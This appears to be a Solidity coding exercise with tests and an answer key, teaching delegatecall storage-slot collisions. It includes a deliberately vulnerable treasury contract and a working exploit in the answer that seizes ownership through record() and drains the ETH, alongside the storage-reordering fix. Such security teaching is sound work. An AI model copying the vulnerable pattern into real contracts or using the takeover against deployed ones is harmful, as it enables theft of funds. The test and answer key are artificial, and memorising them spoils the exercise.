# Problem 1307: Delegatecall Storage Clobber: Exploit and Fix

- **Difficulty:** Medium
- **Topics:** `delegatecall`, storage slots and state-variable order, ownership takeover, exploit and fix tests, Foundry `expectEmit`
- **Source:** Original · [Solidity: delegatecall and libraries](https://docs.soliditylang.org/en/latest/introduction-to-smart-contracts.html#delegatecall-and-libraries), [Solidity: layout of state variables in storage](https://docs.soliditylang.org/en/latest/internals/layout_in_storage.html), [SWC-112: Delegatecall to Untrusted Callee](https://swcregistry.io/docs/SWC-112)

## Real-world context

**From job descriptions:** a bank's smart contract security role asks for "Strong proficiency in Solidity and the EVM, including storage, delegatecall, proxies, signatures, gas behavior, and transaction lifecycle." ([BNY: Blockchain Security Engineer (Smart Contract)](https://web3.career/blockchain-security-engineer-smart-contract-bny/156461)).

Wallets, proxies and plugin systems reuse code through `delegatecall`, and every one of them relies
on the logic contract and the host agreeing on which storage slot holds which variable. Comparing
the two storage layouts is part of every `delegatecall` review, and a mismatch can end in a stolen
contract.

## Problem

`TreasuryVulnerable1307` (given) pools ETH. Anyone may `deposit()`, only the `owner` may
`withdrawAll(to)`. It also publishes exchange-rate observations: anyone may call `record(rate)`,
which forwards to a logic contract with `delegatecall`:

```text
contract RateLogic1307 {                       // deployed earlier, cannot be changed
    uint256 public lastRate;                   // slot 0 of ITS OWN storage
    function setRate(uint256 newRate) external { lastRate = newRate; emit RateRecorded(newRate); }
}

contract TreasuryVulnerable1307 {
    address public owner;                      // slot 0
    uint256 public lastRate;                   // slot 1
    function record(uint256 rate) external {   // delegatecall(RateLogic1307.setRate(rate))
```

`delegatecall` runs the logic's code against the treasury's storage, and storage variables are matched
by slot number, never by name. So `lastRate = newRate` inside the logic writes **slot 0 of the
treasury**, which is `owner`.

**Part 1, exploit.** Write `TreasuryRaider1307.attack()`: with one call to `record` make the raider the
owner of the treasury, then use that ownership to move the whole treasury balance to the raider
(`receive()` is given).

**Part 2, fix.** `Treasury1307` starts as a copy of the vulnerable code. Fix it so that:

- `record(rate)` can only ever change `lastRate`, and `lastRate()` returns the rate that `record`
  stored most recently;
- `owner` is untouched by `record`, so the same attack ends with `withdrawAll` reverting
  `NotOwner(raider)`;
- `record` still goes through `delegatecall` to `RateLogic1307` (the tests expect its `RateRecorded`
  event from the treasury's address).

The logic contract stands for a library that is already deployed and cannot be changed, so the
treasury has to adapt. `deposit()`, `withdrawAll`, the errors, the constructor and the interface are
given.

## Examples

```text
the treasury holds 10 ETH (alice 6, bob 4); the raider calls attack()
  TreasuryVulnerable1307: record(uint160(raider)) writes the raider into slot 0 = owner,
                          withdrawAll pays 10 ETH to the raider; the treasury ends with 0
  Treasury1307:           record only sets lastRate; withdrawAll reverts NotOwner(<raider>),
                          the treasury keeps 10 ETH and its owner
a stranger calls record(250)                            -> lastRate() == 250, owner() unchanged
the owner calls withdrawAll(to) after two record calls  -> pays 10 ETH
```

## Constraints

- Rates are arbitrary `uint256` values (the fuzz test uses the whole range).
- Amounts in the tests stay below 2^96 wei.

## Hints

1. Write down both storage layouts side by side: which treasury variable sits in the slot that
   `setRate` writes?
2. A cast such as `uint256(uint160(addr))` turns an address into a `uint256` whose low 160 bits are
   the address.
3. When a logic contract cannot change, the host changes: give the host the same variable in the
   same slot.

## Starter code

Write your code in [`solidity/src/practice/p1307_delegatecall_storage_clobber.sol`](../solidity/src/practice/p1307_delegatecall_storage_clobber.sol) (replace every `revert("Write your solution here");`, keep the tests unchanged), then run:

```bash
cd solidity
forge test --match-path src/practice/p1307_delegatecall_storage_clobber.sol -vv
```

```solidity
// SPDX-License-Identifier: MIT
pragma solidity ^0.8.28;

import {Test} from "forge-std/Test.sol";

interface ITreasury1307 {
    error NotOwner(address caller);
    error RecordFailed();
    error TransferFailed();

    function owner() external view returns (address);
    function lastRate() external view returns (uint256);
    function deposit() external payable;
    function record(uint256 rate) external;
    function withdrawAll(address payable to) external;
}

/// Given: the deployed logic. Written as a standalone contract, so `lastRate` lives in ITS slot 0.
contract RateLogic1307 {
    event RateRecorded(uint256 rate);

    uint256 public lastRate;

    function setRate(uint256 newRate) external {
        lastRate = newRate;
        emit RateRecorded(newRate);
    }
}

/// Given: the vulnerable treasury. Its slot 0 is `owner`, the slot the logic writes.
contract TreasuryVulnerable1307 is ITreasury1307 {
    address public owner;
    uint256 public lastRate;
    RateLogic1307 public immutable logic;

    constructor(address owner_, RateLogic1307 logic_) {
        owner = owner_;
        logic = logic_;
    }

    function deposit() external payable {}

    function record(uint256 rate) external {
        (bool ok,) = address(logic).delegatecall(abi.encodeCall(RateLogic1307.setRate, (rate)));
        if (!ok) revert RecordFailed();
    }

    function withdrawAll(address payable to) external {
        if (msg.sender != owner) revert NotOwner(msg.sender);
        (bool ok,) = to.call{value: address(this).balance}("");
        if (!ok) revert TransferFailed();
    }
}

/// The treasury under test: FIX IT. It starts out identical to `TreasuryVulnerable1307`.
contract Treasury1307 is ITreasury1307 {
    address public owner;
    uint256 public lastRate;
    RateLogic1307 public immutable logic;

    constructor(address owner_, RateLogic1307 logic_) {
        owner = owner_;
        logic = logic_;
    }

    function deposit() external payable {}

    function record(uint256 rate) external {
        (bool ok,) = address(logic).delegatecall(abi.encodeCall(RateLogic1307.setRate, (rate)));
        if (!ok) revert RecordFailed();
    }

    function withdrawAll(address payable to) external {
        if (msg.sender != owner) revert NotOwner(msg.sender);
        (bool ok,) = to.call{value: address(this).balance}("");
        if (!ok) revert TransferFailed();
    }
}

/// Part 1: take over a treasury through `record`, then empty it.
contract TreasuryRaider1307 {
    ITreasury1307 public immutable treasury;

    constructor(ITreasury1307 treasury_) {
        treasury = treasury_;
    }

    receive() external payable {}

    function attack() external {
        revert("Write your solution here");
    }
}
```

## Tests

<details>
<summary>Show the tests used to check your solution</summary>

```solidity
contract DelegatecallClobberTest1307 is Test {
    RateLogic1307 internal logic;
    ITreasury1307 internal vulnerable;
    ITreasury1307 internal treasury;
    address internal owner = makeAddr("owner");
    address internal alice = makeAddr("alice");
    address internal bob = makeAddr("bob");
    address internal stranger = makeAddr("stranger");
    address payable internal vault = payable(makeAddr("vault"));

    function setUp() public {
        logic = new RateLogic1307();
        vulnerable = new TreasuryVulnerable1307(owner, logic);
        treasury = new Treasury1307(owner, logic);
        _fund(vulnerable);
        _fund(treasury);
    }

    /// alice deposits 6 ETH and bob 4 ETH.
    function _fund(ITreasury1307 target) internal {
        vm.deal(alice, 6 ether);
        vm.prank(alice);
        target.deposit{value: 6 ether}();
        vm.deal(bob, 4 ether);
        vm.prank(bob);
        target.deposit{value: 4 ether}();
    }

    function test_the_raider_takes_over_the_vulnerable_treasury() public {
        TreasuryRaider1307 raider = new TreasuryRaider1307(vulnerable);
        raider.attack();
        assertEq(vulnerable.owner(), address(raider));
        assertEq(address(raider).balance, 10 ether);
        assertEq(address(vulnerable).balance, 0);
    }

    function test_the_same_attack_fails_against_the_fixed_treasury() public {
        TreasuryRaider1307 raider = new TreasuryRaider1307(treasury);
        vm.expectRevert(abi.encodeWithSelector(ITreasury1307.NotOwner.selector, address(raider)));
        raider.attack();
        assertEq(treasury.owner(), owner);
        assertEq(address(treasury).balance, 10 ether);
        assertEq(address(raider).balance, 0);
    }

    function test_record_publishes_the_rate_and_keeps_the_owner() public {
        vm.expectEmit(false, false, false, true, address(treasury));
        emit RateLogic1307.RateRecorded(250);
        vm.prank(stranger);
        treasury.record(250);
        assertEq(treasury.lastRate(), 250);
        assertEq(treasury.owner(), owner);

        vm.prank(stranger);
        treasury.record(300);
        assertEq(treasury.lastRate(), 300, "the latest observation wins");
    }

    function test_a_rate_that_looks_like_an_address_does_not_make_anyone_owner() public {
        vm.prank(stranger);
        treasury.record(uint256(uint160(stranger)));
        assertEq(treasury.owner(), owner);
        assertEq(treasury.lastRate(), uint256(uint160(stranger)));

        vm.prank(stranger);
        vm.expectRevert(abi.encodeWithSelector(ITreasury1307.NotOwner.selector, stranger));
        treasury.withdrawAll(payable(stranger));
        assertEq(address(treasury).balance, 10 ether);
    }

    function test_the_owner_can_still_withdraw_after_rates_were_recorded() public {
        vm.prank(stranger);
        treasury.record(1);
        vm.prank(stranger);
        treasury.record(2);
        vm.prank(owner);
        treasury.withdrawAll(vault);
        assertEq(vault.balance, 10 ether);
        assertEq(address(treasury).balance, 0);
        assertEq(treasury.lastRate(), 2);
    }

    function testFuzz_no_rate_can_change_the_owner(uint256 rate) public {
        vm.prank(stranger);
        treasury.record(rate);
        assertEq(treasury.owner(), owner);
        assertEq(treasury.lastRate(), rate);
    }
}
```

</details>

## Answer

<details>
<summary>Show the answer</summary>

**Idea:** the logic contract was written as a standalone contract, so its only variable `lastRate`
lives in its slot 0. Under `delegatecall` that slot is the treasury's slot 0, which holds `owner`,
and `record` is open to everyone: the caller chooses the 32 bytes that land in `owner`. The
raider passes `uint256(uint160(address(this)))`, becomes the owner and withdraws everything. The fix
declares `lastRate` first in the treasury, so the slot the logic writes is the slot of `lastRate`,
and `owner` moves to slot 1, where nobody writes. Giving the logic and the host a common base
contract with the shared variables is the same idea written once, and is the usual pattern in
upgradeable contracts.

**Solidity concepts:**

- `delegatecall` executes the callee's code in the caller's context: the caller's storage,
  balance and `msg.sender`; variables are matched by slot position, not by name
  ([delegatecall and libraries](https://docs.soliditylang.org/en/latest/introduction-to-smart-contracts.html#delegatecall-and-libraries)).
- State variables get consecutive slots in declaration order, so reordering them moves their data
  ([layout in storage](https://docs.soliditylang.org/en/latest/internals/layout_in_storage.html)).
- A Solidity `library` cannot declare state variables; it reaches the caller's storage only through
  `storage` pointer parameters, so no layout has to match by position
  ([libraries](https://docs.soliditylang.org/en/latest/contracts.html#libraries)).
- A low-level `delegatecall` returns a success flag that must be checked.
- Foundry: `vm.expectEmit(false, false, false, true, emitter)` checks an event's data and the
  address that emitted it.

```solidity
// SPDX-License-Identifier: MIT
pragma solidity ^0.8.28;

import {Test} from "forge-std/Test.sol";

interface ITreasury1307 {
    error NotOwner(address caller);
    error RecordFailed();
    error TransferFailed();

    function owner() external view returns (address);
    function lastRate() external view returns (uint256);
    function deposit() external payable;
    function record(uint256 rate) external;
    function withdrawAll(address payable to) external;
}

/// Given: the deployed logic. Written as a standalone contract, so `lastRate` lives in ITS slot 0.
contract RateLogic1307 {
    event RateRecorded(uint256 rate);

    uint256 public lastRate;

    function setRate(uint256 newRate) external {
        lastRate = newRate;
        emit RateRecorded(newRate);
    }
}

/// Given: the vulnerable treasury. Its slot 0 is `owner`, the slot the logic writes.
contract TreasuryVulnerable1307 is ITreasury1307 {
    address public owner;
    uint256 public lastRate;
    RateLogic1307 public immutable logic;

    constructor(address owner_, RateLogic1307 logic_) {
        owner = owner_;
        logic = logic_;
    }

    function deposit() external payable {}

    function record(uint256 rate) external {
        (bool ok,) = address(logic).delegatecall(abi.encodeCall(RateLogic1307.setRate, (rate)));
        if (!ok) revert RecordFailed();
    }

    function withdrawAll(address payable to) external {
        if (msg.sender != owner) revert NotOwner(msg.sender);
        (bool ok,) = to.call{value: address(this).balance}("");
        if (!ok) revert TransferFailed();
    }
}

/// The treasury under test: FIX IT. It starts out identical to `TreasuryVulnerable1307`.
contract Treasury1307 is ITreasury1307 {
    uint256 public lastRate;
    address public owner;
    RateLogic1307 public immutable logic;

    constructor(address owner_, RateLogic1307 logic_) {
        owner = owner_;
        logic = logic_;
    }

    function deposit() external payable {}

    function record(uint256 rate) external {
        (bool ok,) = address(logic).delegatecall(abi.encodeCall(RateLogic1307.setRate, (rate)));
        if (!ok) revert RecordFailed();
    }

    function withdrawAll(address payable to) external {
        if (msg.sender != owner) revert NotOwner(msg.sender);
        (bool ok,) = to.call{value: address(this).balance}("");
        if (!ok) revert TransferFailed();
    }
}

/// Part 1: take over a treasury through `record`, then empty it.
contract TreasuryRaider1307 {
    ITreasury1307 public immutable treasury;

    constructor(ITreasury1307 treasury_) {
        treasury = treasury_;
    }

    receive() external payable {}

    function attack() external {
        treasury.record(uint256(uint160(address(this))));
        treasury.withdrawAll(payable(address(this)));
    }
}
```

Full tested solution: [`solidity/src/solutions/p1307_delegatecall_storage_clobber.sol`](../solidity/src/solutions/p1307_delegatecall_storage_clobber.sol)

</details>
